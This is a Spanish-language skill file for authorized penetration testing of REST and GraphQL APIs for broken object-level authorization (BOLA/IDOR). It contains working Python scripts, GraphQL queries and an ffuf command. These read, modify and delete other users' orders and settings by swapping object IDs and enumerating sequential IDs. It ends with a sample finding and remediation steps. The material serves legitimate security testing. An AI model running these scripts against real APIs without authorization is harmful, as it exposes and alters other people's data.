---
name: pruebas-de-autorizacion-rota-a-nivel-de-objeto-en-api
description: 'Prueba API REST y GraphQL en busca de Autorización Rota a Nivel de Objeto (BOLA/IDOR,
  OWASP API1:2023) interceptando llamadas a API, identificando parámetros de ID de objeto (ID
  numéricos, UUID, slugs) y sustituyendo sistemáticamente los ID pertenecientes a otros usuarios
  para verificar si el servidor aplica autorización por objeto. Úsese cuando se solicite
  probar BOLA o IDOR en una API, verificar la autorización a nivel de objeto o evaluar una API
  en busca de omisión de control de acceso.

  '
domain: cybersecurity
subdomain: api-security
tags:
- seguridad-de-api
- owasp
- bola
- idor
- autorizacion
- seguridad-rest
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1552.001
- T1027
- T1070
---
# Pruebas de Autorización Rota a Nivel de Objeto en API

## Cuándo Usar

- Al evaluar API REST o GraphQL que usan identificadores de objeto en rutas URL, parámetros de consulta o cuerpos de solicitud
- Al realizar evaluaciones OWASP API Security Top 10 donde se debe probar API1:2023 (BOLA)
- Al probar aplicaciones SaaS multiinquilino donde los usuarios de diferentes inquilinos no deben acceder a los datos de los demás
- Al validar que los endpoints de API apliquen verificaciones de autorización por objeto más allá de la simple autenticación
- Al evaluar API después de agregar nuevos endpoints para garantizar que el middleware de autorización se aplique de forma consistente

**No usar** sin autorización por escrito del propietario de la API. Las pruebas de BOLA implican acceder o intentar acceder a datos de otros usuarios, lo cual requiere permiso explícito.

## Requisitos Previos

- Autorización por escrito que especifique los endpoints de API objetivo y el alcance de las pruebas
- Al menos dos cuentas de prueba con diferentes niveles de privilegio y conjuntos de datos distintos
- Burp Suite Professional u OWASP ZAP configurado como proxy de interceptación
- Tokens de autenticación (JWT, cookies de sesión, claves de API) para cada cuenta de prueba
- Documentación de API (especificación OpenAPI/Swagger) o acceso para enumerar endpoints
- Python 3.10+ con la biblioteca `requests` para pruebas con scripts
- Extensión Autorize de Burp instalada para la detección automatizada de BOLA

## Flujo de Trabajo

### Paso 1: Descubrimiento de Endpoints de API y Mapeo de ID de Objetos

Enumere todos los endpoints de API e identifique parámetros que hagan referencia a objetos:

**Desde la Especificación OpenAPI/Swagger:**
```bash
# Download and parse the OpenAPI spec
curl -s https://target-api.example.com/api/docs/swagger.json | python3 -m json.tool

# Extract all endpoints with path parameters
curl -s https://target-api.example.com/api/docs/swagger.json | \
  python3 -c "
import json, sys
spec = json.load(sys.stdin)
for path, methods in spec.get('paths', {}).items():
    for method, details in methods.items():
        if method in ('get','post','put','patch','delete'):
            params = [p['name'] for p in details.get('parameters',[]) if p.get('in') in ('path','query')]
            if params:
                print(f'{method.upper()} {path} -> params: {params}')
"
```

**Desde el Tráfico de Burp Suite:**
1. Navegue por la aplicación como Usuario A, ejerciendo todas las funciones que implican creación y recuperación de datos
2. En Burp, vaya a `Target > Site Map` y filtre por rutas de API (por ejemplo, `/api/v1/`, `/graphql`)
3. Busque patrones: `/api/v1/users/{id}`, `/api/v1/orders/{order_id}`, `/api/v1/documents/{doc_uuid}`
4. Anote el formato de ID de objeto: enteros secuenciales (predecibles), UUID (menos predecibles) o valores codificados

**Clasificación de Tipos de ID de Objeto:**

| Tipo de ID | Ejemplo | Predecibilidad | Riesgo BOLA |
|------------|---------|----------------|-------------|
| Entero Secuencial | `/orders/1042` | Alta - incrementar/decrementar | Crítico |
| UUID v4 | `/orders/550e8400-e29b-41d4-a716-446655440000` | Baja - aleatorio | Medio (si se filtra) |
| Codificado/Con hash | `/orders/base64encodedvalue` | Media - decodificar y predecir | Alto |
| Compuesto | `/users/42/orders/1042` | Alta - múltiples ID para intercambiar | Crítico |
| Slug | `/profiles/john-doe` | Media - adivinar nombres de usuario | Alto |

### Paso 2: Captura de Solicitudes Base con Usuario Autenticado

Capture solicitudes legítimas para el Usuario A y el Usuario B:

```python
import requests

BASE_URL = "https://target-api.example.com/api/v1"

# User A credentials
user_a_token = "Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9..."
user_a_headers = {"Authorization": user_a_token, "Content-Type": "application/json"}

# User B credentials
user_b_token = "Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9..."
user_b_headers = {"Authorization": user_b_token, "Content-Type": "application/json"}

# Step 1: Identify User A's objects
user_a_profile = requests.get(f"{BASE_URL}/users/me", headers=user_a_headers)
user_a_id = user_a_profile.json()["id"]  # e.g., 1001

user_a_orders = requests.get(f"{BASE_URL}/users/{user_a_id}/orders", headers=user_a_headers)
user_a_order_ids = [o["id"] for o in user_a_orders.json()["orders"]]  # e.g., [5001, 5002]

# Step 2: Identify User B's objects
user_b_profile = requests.get(f"{BASE_URL}/users/me", headers=user_b_headers)
user_b_id = user_b_profile.json()["id"]  # e.g., 1002

user_b_orders = requests.get(f"{BASE_URL}/users/{user_b_id}/orders", headers=user_b_headers)
user_b_order_ids = [o["id"] for o in user_b_orders.json()["orders"]]  # e.g., [5003, 5004]

print(f"User A (ID: {user_a_id}): Orders {user_a_order_ids}")
print(f"User B (ID: {user_b_id}): Orders {user_b_order_ids}")
```

### Paso 3: Pruebas BOLA - Escalada de Privilegios Horizontal

Intente acceder a los objetos del Usuario B utilizando la autenticación del Usuario A:

```python
import json

results = []

# Test 1: Access User B's profile with User A's token
resp = requests.get(f"{BASE_URL}/users/{user_b_id}", headers=user_a_headers)
results.append({
    "test": "Access other user profile",
    "endpoint": f"GET /users/{user_b_id}",
    "auth": "User A",
    "status": resp.status_code,
    "vulnerable": resp.status_code == 200,
    "data_leaked": list(resp.json().keys()) if resp.status_code == 200 else None
})

# Test 2: Access User B's orders with User A's token
for order_id in user_b_order_ids:
    resp = requests.get(f"{BASE_URL}/orders/{order_id}", headers=user_a_headers)
    results.append({
        "test": f"Access other user order {order_id}",
        "endpoint": f"GET /orders/{order_id}",
        "auth": "User A",
        "status": resp.status_code,
        "vulnerable": resp.status_code == 200
    })

# Test 3: Modify User B's order with User A's token
resp = requests.patch(
    f"{BASE_URL}/orders/{user_b_order_ids[0]}",
    headers=user_a_headers,
    json={"status": "cancelled"}
)
results.append({
    "test": "Modify other user order",
    "endpoint": f"PATCH /orders/{user_b_order_ids[0]}",
    "auth": "User A",
    "status": resp.status_code,
    "vulnerable": resp.status_code in (200, 204)
})

# Test 4: Delete User B's resource with User A's token
resp = requests.delete(f"{BASE_URL}/orders/{user_b_order_ids[0]}", headers=user_a_headers)
results.append({
    "test": "Delete other user order",
    "endpoint": f"DELETE /orders/{user_b_order_ids[0]}",
    "auth": "User A",
    "status": resp.status_code,
    "vulnerable": resp.status_code in (200, 204)
})

# Print results
for r in results:
    status = "VULNERABLE" if r["vulnerable"] else "SECURE"
    print(f"[{status}] {r['test']}: {r['endpoint']} -> HTTP {r['status']}")
```

### Paso 4: Técnicas Avanzadas de BOLA

Pruebe patrones de BOLA menos obvios:

```python
# Technique 1: Parameter pollution - send both IDs
resp = requests.get(
    f"{BASE_URL}/orders/{user_a_order_ids[0]}?order_id={user_b_order_ids[0]}",
    headers=user_a_headers
)
print(f"Parameter pollution: {resp.status_code}")

# Technique 2: JSON body object ID override
resp = requests.post(
    f"{BASE_URL}/orders/details",
    headers=user_a_headers,
    json={"order_id": user_b_order_ids[0]}
)
print(f"Body ID override: {resp.status_code}")

# Technique 3: Array of IDs - include other user's IDs in batch request
resp = requests.post(
    f"{BASE_URL}/orders/batch",
    headers=user_a_headers,
    json={"order_ids": user_a_order_ids + user_b_order_ids}
)
print(f"Batch ID inclusion: {resp.status_code}, returned {len(resp.json().get('orders',[]))} orders")

# Technique 4: Numeric ID manipulation for sequential IDs
for offset in range(-5, 6):
    test_id = user_a_order_ids[0] + offset
    if test_id not in user_a_order_ids:
        resp = requests.get(f"{BASE_URL}/orders/{test_id}", headers=user_a_headers)
        if resp.status_code == 200:
            owner = resp.json().get("user_id", "unknown")
            if str(owner) != str(user_a_id):
                print(f"BOLA: Order {test_id} belongs to user {owner}, accessible by User A")

# Technique 5: Swap object ID in nested resource paths
resp = requests.get(
    f"{BASE_URL}/users/{user_b_id}/orders/{user_b_order_ids[0]}/invoice",
    headers=user_a_headers
)
print(f"Nested resource BOLA: {resp.status_code}")

# Technique 6: Method switching - GET may be blocked but PUT allowed
for method in ['GET', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS']:
    resp = requests.request(
        method,
        f"{BASE_URL}/users/{user_b_id}/settings",
        headers=user_a_headers,
        json={"notifications": False} if method in ('PUT', 'PATCH') else None
    )
    if resp.status_code not in (401, 403, 405):
        print(f"Method {method} on other user settings: {resp.status_code}")
```

### Paso 5: Detección Automatizada de BOLA con Autorize (Burp Suite)

Configure Autorize para la detección automatizada:

1. Instale Autorize desde la BApp Store en Burp Suite Professional
2. En la pestaña Autorize, pegue la cookie o el encabezado de autenticación del Usuario B
3. Configure los filtros de interceptación:
   - Include: `.*\/api\/.*` (solo rutas de API)
   - Exclude: `.*\.(js|css|png|jpg)$` (omitir activos estáticos)
4. Configure el detector de cumplimiento:
   - Agregue condiciones en las que la longitud de la respuesta o el código de estado difiera entre el Usuario A y el Usuario B
   - Marque como "enforced" si el Usuario A obtiene `403`/`401` para los recursos del Usuario B
   - Marque como "bypassed" si el Usuario A obtiene `200` con los datos del Usuario B
5. Navegue por la aplicación como Usuario A; Autorize reproduce automáticamente cada solicitud con el token del Usuario B
6. Revise la tabla de resultados de Autorize:
   - Verde = Autorización aplicada (seguro)
   - Rojo = Autorización omitida (vulnerabilidad BOLA)
   - Naranja = Requiere revisión manual (respuesta ambigua)

### Paso 6: Pruebas de BOLA en GraphQL

```graphql
# Test BOLA in GraphQL queries using node/ID relay pattern
# User A queries User B's order by global relay ID
query {
  node(id: "T3JkZXI6NTAwMw==") {  # Base64 of "Order:5003" (User B's)
    ... on Order {
      id
      totalAmount
      shippingAddress {
        street
        city
      }
      items {
        productName
        quantity
      }
    }
  }
}

# Test nested object access through relationships
query {
  user(id: "1002") {  # User B's ID
    email
    phoneNumber
    orders {
      edges {
        node {
          id
          totalAmount
          paymentMethod {
            lastFourDigits
          }
        }
      }
    }
  }
}
```

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **BOLA** | Autorización rota a nivel de objeto (OWASP API1:2023): la API no verifica si el usuario autenticado tiene permiso para acceder al objeto específico referenciado en la solicitud |
| **IDOR** | Referencia directa insegura a objetos: término estrechamente relacionado en el que la aplicación usa entrada controlable por el usuario para acceder directamente a objetos sin verificaciones de autorización |
| **Escalada de Privilegios Horizontal** | Acceso a recursos pertenecientes a otro usuario con el mismo nivel de privilegio mediante la manipulación de identificadores de objeto |
| **Escalada de Privilegios Vertical** | Acceso a recursos o funciones restringidas a un nivel de privilegio superior (por ejemplo, un usuario normal accediendo a endpoints de administrador) |
| **Enumeración de ID de Objeto** | Predicción de identificadores de objeto válidos mediante el análisis de su formato (enteros secuenciales, patrones UUID, valores codificados) |
| **Autorize** | Extensión de Burp Suite que automatiza las pruebas de autorización reproduciendo solicitudes con diferentes tokens de usuario |

## Herramientas y Sistemas

- **Burp Suite Professional**: Proxy de interceptación para capturar y manipular solicitudes de API con la extensión Autorize para pruebas automatizadas de BOLA
- **OWASP ZAP**: Alternativa de código abierto con el complemento Access Control Testing para pruebas de límites de autorización
- **Autorize**: Extensión de Burp que detecta automáticamente el cumplimiento de la autorización reproduciendo solicitudes con diferentes contextos de usuario
- **Postman**: Plataforma de pruebas de API para elaborar y reproducir solicitudes con diferentes tokens de autenticación en colecciones
- **ffuf**: Fuzzer web capaz de enumerar ID de objeto a escala: `ffuf -u https://api.example.com/orders/FUZZ -w ids.txt -H "Authorization: Bearer token"`

## Escenarios Comunes

### Escenario: Evaluación BOLA en API de Comercio Electrónico

**Contexto**: Una plataforma de comercio electrónico expone una API REST para su aplicación móvil. La API utiliza ID enteros secuenciales para pedidos, usuarios y direcciones. Se proporcionan dos cuentas de prueba: un cliente normal (Usuario A, ID 1001) y otro cliente (Usuario B, ID 1002).

**Enfoque**:
1. Mapear todos los endpoints desde la especificación Swagger en `/api/docs`: identificar 47 endpoints, 23 de los cuales aceptan ID de objeto
2. Capturar las solicitudes del Usuario A para sus propios recursos: perfil, pedidos, direcciones, métodos de pago, lista de deseos
3. Reemplazar sistemáticamente los ID de objeto del Usuario A con los ID del Usuario B en los 23 endpoints
4. Descubrir que `GET /api/v1/orders/{id}` devuelve cualquier pedido independientemente de la propiedad (BOLA en lectura)
5. Descubrir que `PATCH /api/v1/addresses/{id}` permite modificar la dirección de cualquier usuario (BOLA en escritura)
6. Descubrir que `GET /api/v1/users/{id}/payment-methods` filtra los últimos cuatro dígitos de la tarjeta de pago de cualquier usuario
7. Probar el endpoint por lotes `POST /api/v1/orders/export`: acepta una matriz de ID de pedido y los exporta todos sin verificar la propiedad
8. Verificar que `DELETE /api/v1/orders/{id}` devuelve correctamente `403` para pedidos que no pertenecen al usuario (autorización aplicada)

**Errores Comunes**:
- Probar únicamente solicitudes `GET` y pasar por alto BOLA en métodos `PUT`/`PATCH`/`DELETE` que permiten modificar o destruir datos
- Asumir que los UUID previenen BOLA: los UUID son menos predecibles, pero pueden filtrarse en respuestas de API, registros o parámetros de URL
- No probar rutas de recursos anidadas donde la autorización puede verificarse en el recurso padre pero no en el hijo
- Pasar por alto BOLA en endpoints masivos o por lotes que aceptan matrices de ID de objeto
- No considerar que diferentes versiones de la API (`v1` frente a `v2`) pueden tener implementaciones de autorización distintas

## Formato de Salida

```
## Finding: Broken Object Level Authorization in Order API

**ID**: API-BOLA-001
**Severity**: High (CVSS 7.5)
**OWASP API**: API1:2023 - Broken Object Level Authorization
**Affected Endpoints**:
  - GET /api/v1/orders/{id}
  - PATCH /api/v1/addresses/{id}
  - GET /api/v1/users/{id}/payment-methods
  - POST /api/v1/orders/export

**Description**:
The API does not enforce object-level authorization on order retrieval,
address modification, payment method viewing, or order export endpoints.
An authenticated user can access or modify any other user's resources by
substituting object IDs in the request. Sequential integer IDs make
enumeration trivial.

**Proof of Concept**:
1. Authenticate as User A (ID 1001): POST /api/v1/auth/login
2. Retrieve User A's order: GET /api/v1/orders/5001 -> 200 OK (legitimate)
3. Access User B's order: GET /api/v1/orders/5003 -> 200 OK (BOLA - returns full order details)
4. Modify User B's address: PATCH /api/v1/addresses/2002 -> 200 OK (BOLA - address changed)

**Impact**:
- Read access to all 850,000+ customer orders including shipping addresses and order contents
- Write access to any customer's delivery address, enabling package redirection
- Exposure of partial payment card data for all customers

**Remediation**:
1. Implement object-level authorization middleware that verifies the authenticated user owns the requested resource
2. Use authorization checks at the data access layer: `WHERE order.user_id = authenticated_user.id`
3. Replace sequential integer IDs with UUIDs to reduce predictability (defense in depth, not a fix alone)
4. Add authorization tests to the CI/CD pipeline for every endpoint that accepts object IDs
5. Implement rate limiting per user to slow enumeration attempts
```
